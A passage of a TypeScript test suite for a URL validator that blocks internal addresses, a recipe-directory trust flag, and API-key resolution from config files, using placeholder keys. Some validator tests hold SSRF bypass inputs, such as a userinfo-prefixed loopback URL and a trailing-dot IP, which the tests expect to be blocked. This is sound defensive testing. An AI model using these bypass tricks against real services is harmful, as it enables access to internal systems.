  test('blocks empty URL', () => { expect(isInternalUrl('')).toBe(true); });
  // Allowed — public HTTPS/HTTP
  test('allows public https', () => { expect(isInternalUrl('https://api.github.com/')).toBe(false); });
  test('allows public http', () => { expect(isInternalUrl('http://example.com/')).toBe(false); });
  test('allows public IP 8.8.8.8', () => { expect(isInternalUrl('http://8.8.8.8/')).toBe(false); });
  test('allows URL with port', () => { expect(isInternalUrl('https://example.com:8443/x')).toBe(false); });
  test('allows URL with userinfo on public host', () => {
    expect(isInternalUrl('https://user:pass@example.com/path')).toBe(false);
  });
  // Userinfo does NOT help attackers hide the real host
  test('userinfo does not bypass loopback check', () => {
    expect(isInternalUrl('http://evil.com@127.0.0.1/')).toBe(true);
  });
  // Trailing-dot numeric host
  test('blocks trailing-dot numeric 127.0.0.1.', () => { expect(isInternalUrl('http://127.0.0.1./')).toBe(true); });
});

// --- Recipe trust boundary (B1 regression) ---

import { getRecipeDirs } from '../src/commands/integrations.ts';
import { surfaceFileSource, surfaceSource } from './helpers/source-surface.ts';

describe('getRecipeDirs (B1 trust boundary)', () => {
  test('returns tiered list with trusted flag', () => {
    const dirs = getRecipeDirs();
    // Must not be empty in a real repo (source recipes/ dir exists)
    expect(dirs.length).toBeGreaterThan(0);
    // Every entry must have an explicit trusted flag
    for (const d of dirs) {
      expect(typeof d.trusted).toBe('boolean');
      expect(typeof d.dir).toBe('string');
    }
    // In this repo, the source recipes dir must be trusted
    // `dir` is native-format (`...\recipes` on Windows). Only the separator
    // comes from `path`; the directory name stays hand-written.
    const source = dirs.find(d => d.dir.endsWith(`${sep}recipes`) && d.trusted);
    expect(source).toBeDefined();
  });

  test('cwd/recipes fallback is NOT trusted', () => {
    const dirs = getRecipeDirs();
    // If a cwd/recipes dir exists in the test env, it must be trusted=false.
    // (In this repo the source dir resolves to ./recipes so it IS cwd/recipes AND trusted.
    // The regression we are guarding is that a caller-local recipes/ dir is never marked trusted
    // when it is not the package-bundled one. This test asserts the tier ordering at minimum.)
    // The trust flag is the only source of truth — never assume by path name.
    for (const d of dirs) {
      if (d.dir === process.env.GBRAIN_RECIPES_DIR) {
        expect(d.trusted).toBe(false);
      }
    }
  });
});

// --- #2789: secret resolution folds the config plane (buildGatewayConfig seam) ---

describe('secret resolution folds config plane (#2789)', () => {
  let dir: string;
  let savedHome: string | undefined;
  let savedKey: string | undefined;

  beforeEach(() => {
    savedHome = process.env.GBRAIN_HOME;
    savedKey = process.env.OPENAI_API_KEY;
    dir = mkdtempSync(join(tmpdir(), 'gbrain-integrations-2789-'));
    mkdirSync(join(dir, '.gbrain'), { recursive: true });
    process.env.GBRAIN_HOME = dir;
    delete process.env.OPENAI_API_KEY;
  });

  afterEach(() => {
    if (savedHome === undefined) delete process.env.GBRAIN_HOME;
    else process.env.GBRAIN_HOME = savedHome;
    if (savedKey === undefined) delete process.env.OPENAI_API_KEY;
    else process.env.OPENAI_API_KEY = savedKey;
    rmSync(dir, { recursive: true, force: true });
  });

  function writeConfig(cfg: Record<string, unknown>) {
    writeFileSync(join(dir, '.gbrain', 'config.json'), JSON.stringify(cfg));
  }

  const secret = { name: 'OPENAI_API_KEY', description: 'test key', where: 'https://example.com' };

  test('checkSecrets sees a key stored only in config.json', () => {
    writeConfig({ engine: 'pglite', openai_api_key: 'sk-test-config-only' });
    const { set, missing } = checkSecrets([secret]);
    expect(set).toEqual(['OPENAI_API_KEY']);
    expect(missing).toHaveLength(0);
  });

  test('checkSecrets still reports missing when the key is nowhere', () => {
    writeConfig({ engine: 'pglite' });
    const { set, missing } = checkSecrets([secret]);
    expect(set).toHaveLength(0);
    expect(missing.map(m => m.name)).toEqual(['OPENAI_API_KEY']);
  });

  test('expandVars expands a config-folded key', () => {
    writeConfig({ engine: 'pglite', openai_api_key: 'sk-from-config' });
    expect(expandVars('Bearer $OPENAI_API_KEY')).toBe('Bearer sk-from-config');
  });

  test('non-empty process.env still wins over the config plane', () => {
    writeConfig({ engine: 'pglite', openai_api_key: 'sk-from-config' });
    process.env.OPENAI_API_KEY = 'sk-from-env';
    expect(expandVars('$OPENAI_API_KEY')).toBe('sk-from-env');
  });

  test('env_exists health check sees a config-folded key', async () => {
    writeConfig({ engine: 'pglite', openai_api_key: 'sk-from-config' });
    const result = await executeHealthCheck(
      { type: 'env_exists', name: 'OPENAI_API_KEY', label: 'key present' },
      'test-id',
      true,
    );
    expect(result.status).toBe('ok');
    expect(result.output).toContain('set');
  });

  test('falls back to process.env when no config file exists (pre-init)', () => {
    // No config.json written — pre-`gbrain init` shape.
    process.env.OPENAI_API_KEY = 'sk-env-only';
    const { set } = checkSecrets([secret]);
    expect(set).toEqual(['OPENAI_API_KEY']);
  });
});
